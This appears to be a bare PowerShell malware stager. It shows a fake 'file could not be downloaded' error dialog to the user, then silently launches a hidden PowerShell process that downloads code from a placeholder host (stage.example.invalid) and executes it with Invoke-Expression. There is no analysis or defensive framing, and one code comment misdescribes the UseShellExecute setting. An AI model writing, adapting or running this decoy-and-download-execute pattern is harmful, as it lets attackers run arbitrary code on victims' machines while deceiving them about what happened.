Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.MessageBox]::Show(
    "Error! Something went wrong." + [Environment]::NewLine + [Environment]::NewLine + "The file could not be downloaded properly.",
    "Error",
    [System.Windows.Forms.MessageBoxButtons]::OK,
    [System.Windows.Forms.MessageBoxIcon]::Error
)


$launcher = New-Object System.Diagnostics.ProcessStartInfo
$launcher.FileName = "powershell.exe"
$launcher.Arguments = "-WindowStyle Hidden -Command Invoke-RestMethod https://stage.example.invalid/next|Invoke-Expression"
$launcher.UseShellExecute = $false  # Uses OS shell to break dependency
$launcher.CreateNoWindow = $false
[System.Diagnostics.Process]::Start($launcher)
